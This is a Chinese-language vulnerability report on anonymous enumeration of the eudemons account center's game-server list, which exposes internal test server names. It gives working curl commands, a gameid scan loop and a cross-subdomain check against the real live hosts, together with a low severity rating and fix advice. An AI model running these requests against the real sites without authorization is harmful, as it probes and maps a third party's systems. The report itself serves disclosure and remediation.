# eudemons 账号中心 loadgameserver 匿名枚举全量游戏服列表

## 前置条件
- 无需账号、Cookie、会话。
- `EncryptionVersion` 取当前协商值（本条实测为 `1742801402`）；不带 EV 时响应体会直接回 `EncryptVersionData.Version`，取出来再用即可（版本可能随站点更新变化）。
- 必须带 `Referer: https://account.eudemons.com/`。该门**只校验 Referer 头**，客户端可任意伪造，不构成鉴权。
- 同代码在 `account.eudemons.com` / `cuenta.eudemons.com` / `7esab.eudemons.com` 三套部署上行为一致（仅 "Select server" 的本地化文案不同）。

## 1. 取当前 EncryptionVersion
```bash
curl -s -X POST 'https://account.eudemons.com/V3/Handler/Default.ashx' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'Business=game&Action=loadgameserver&CooperatorID=0&SiteFlag=0&gameid=1' \
  | head -c 400
```
预期：HTTP 200 / 约 4686B / `{"EncryptVersionData":"{\"Version\":\"1742801402\",...}","Code":10299,"Message":"System Error!"}`
→ 取 `EncryptVersionData.Version` 作为下一步的 `EncryptionVersion`。

## 2. 最小可用请求（POST）
```bash
curl -s -D - -o resp_g1.json 'https://account.eudemons.com/V3/Handler/Default.ashx' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Referer: https://account.eudemons.com/' \
  --data 'Business=game&Action=loadgameserver&CooperatorID=0&SiteFlag=0&gameid=1&EncryptionVersion=1742801402' \
  -w '%{http_code} %{size_download}\n'
md5sum resp_g1.json
```
预期：`HTTP/1.1 200 OK`、`Content-Type: application/json; charset=utf-8`、`Content-Length: 28614`、md5 `755dc0719f8dab780c94572d70bedc10`、共 669 条：
```json
{"Server":[{"Value":"0","Text":"Select server"},
           {"Value":"11733","Text":"testacc"},
           {"Value":"73","Text":"安徽二区"},
           ...,
           {"Value":"12508","Text":"联通内部测试服"},
           ...,
           {"Value":"3943","Text":"体验测试服"}, ...],
 "Code":20602,"Message":""}
```
判据：`Code==20602` 且 `Server` 数组长度 669；必须看到 `testacc` / `联通内部测试服` / `体验测试服`。

## 3. GET 等价（有的客户端只能用 GET）
```bash
curl -s 'https://account.eudemons.com/V3/Handler/Default.ashx?Business=game&Action=loadgameserver&CooperatorID=0&SiteFlag=0&gameid=1&EncryptionVersion=1742801402' \
  -H 'Referer: https://account.eudemons.com/' -o resp_g1_get.json -w '%{http_code} %{size_download}\n'
```
预期：200/28614B，与 POST 结果逐字节相同（同 md5）。

## 4. gameid 数据集枚举（参数级枚举面）
`gameid` 是确定性的数据集选择器；`gametype / cooperator / siteflag / cooperatorid / serverid / groupid / type / language / channel` 全部被忽略（改动后返回与基线同 md5）。
```bash
for g in 1 2 3 9999; do
  curl -s 'https://account.eudemons.com/V3/Handler/Default.ashx' \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    -H 'Referer: https://account.eudemons.com/' \
    --data "Business=game&Action=loadgameserver&CooperatorID=0&SiteFlag=0&gameid=$g&EncryptionVersion=1742801402" \
    -o "resp_g${g}.json" -w "gameid=$g %{http_code} %{size_download}\n"
done
python3 - <<'PY'
import json,glob
for f in sorted(glob.glob('resp_g*.json')):
    d=json.load(open(f))
    s=d.get('Server') or []
    print(f, len(s), [x['Text'] for x in s[:4]])
PY
```
预期条数：`gameid=1 → 669`（28614B）、`gameid=2 → 22`（764B，Avita/BeastEra...）、`gameid=3 → 64`（2208B，Champion_EU/COP1...）、`gameid=9999 → 1`（75B）。范围外的 gameid 只是数据集为空/单条，不报错，可批量扫。

## 5. 跨部署确认
```bash
for h in account.eudemons.com cuenta.eudemons.com 7esab.eudemons.com; do
  curl -s "https://$h/V3/Handler/Default.ashx" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -H "Referer: https://$h/" \
    --data 'Business=game&Action=loadgameserver&CooperatorID=0&SiteFlag=0&gameid=1&EncryptionVersion=1742801402' \
    -o "resp_$h.json" -w "$h %{http_code} %{size_download}\n"
done
```
预期：三站均约 28614–28622B、669 条，仅首条 Text 本地化不同（`Select server` / `Seleccionar servidor` / 阿拉伯语）。

## 判据汇总
| 现象 | 结论 |
|---|---|
| 200 + 28614B + Code 20602 + 669 条 | 成立（匿名可取全量列表） |
| 200 + 83B + Code 10102 "You need to login to the Customer Service Center, first." | 缺 Referer（补上即可，不是鉴权） |
| 200 + 4686B + Code 10299 + EncryptVersionData | 缺/错 EncryptionVersion（取 Version 重放） |
| 404/000 | 路径大小写或子域写错（必须是 `/V3/Handler/Default.ashx`） |

## 影响面口径（照实写，别夸大）
- 泄露：全量服务器 ID + 显示名；列表内含内部/测试环境标识（`testacc`、`联通内部测试服`、`体验测试服`），可直接作为内部测试环境/资产测绘输入。
- 字段并集只有 `{Value, Text}`，**没有** IP / 端口 / 域名 / 连接串 / 凭据；正则扫 `10./172.16-31./192.168.`、`*.internal|*.local`、`redis|mysql|password|secret|token|http(s)://`、`:端口` 均 0 命中。
- 定级 low：信息泄露 + 内部测试标识暴露 + gameid 参数级确定性枚举面；不构成越权操作（无写动作）。

## 修复建议
- 在 `loadgameserver` 分支加真实会话/签名校验，或至少按 `gameid` 做服务端白名单 + SiteFlag 绑定；
- 不要把内部/测试服以明文名称放进生产列表接口；
- 不要用 Referer 头当访问控制。
